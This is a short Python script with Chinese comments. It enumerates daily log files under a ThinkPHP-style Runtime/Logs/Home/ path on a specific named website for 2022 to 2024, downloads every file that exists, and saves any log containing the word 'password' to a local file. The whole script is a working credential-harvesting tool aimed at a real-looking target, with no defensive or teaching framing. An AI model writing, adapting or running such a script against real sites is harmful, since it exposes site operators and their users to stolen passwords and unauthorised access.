# 导入requests模块，用于发送HTTP请求
import requests
 
# 定义测试用的URL
testurl= "http://www.dygyg.com/Runtime/Logs/Home/25_06_18.log"
 
# 目标URL的基础部分
url = "http://www.dygyg.com/Runtime/Logs/Home/"
 
# 定义一个函数，用于生成指定年份的日志文件URL
def logtime(url, years):
    # 存储生成的URL列表
    nurls = []
    # 遍历月份
    for month in range(1, 13):
        # 遍历日期
        for day in range(1, 32):
            # 格式化月份和日期，确保单数月份和日期前面有0
            if month < 10:
                if day < 10:
                    nurls.append(url + "%s_0%s_0%s.log" % (years, month, day))
                else:
                    nurls.append(url + "%s_0%s_%s.log" % (years, month, day))
            else:
                if day < 10:
                    nurls.append(url + "%s_%s_0%s.log" % (years, month, day))
                else:
                    nurls.append(url + "%s_%s_%s.log" % (years, month, day))
    return nurls
 
# 测试logtime函数
# print(logtime(url,19))
 
# 需要搜索的年份列表
years = [24, 23, 22]
 
# 遍历年份列表
for year in years:
    # 调用logtime函数，生成对应年份的所有日期的日志文件URL
    nurls = logtime(url, year)
    # 遍历生成的所有日志文件的URL
    for j in nurls:
        # 发送HTTP GET请求，获取每个日志文件的内容
        result = requests.get(j)
        # 如果HTTP响应状态码为200（表示请求成功）
        if result.status_code == 200:
            # 打印当前正在处理的日志文件URL
            print(j)
            # 检查响应内容是否包含关键词"password"
            if "password" in result.text:
                # 如果找到包含"password"的日志文件，将文件内容追加写入名为"password.txt"的文件中
                with open("password.txt", "a", encoding="utf-8") as f:
                    f.write(result.text)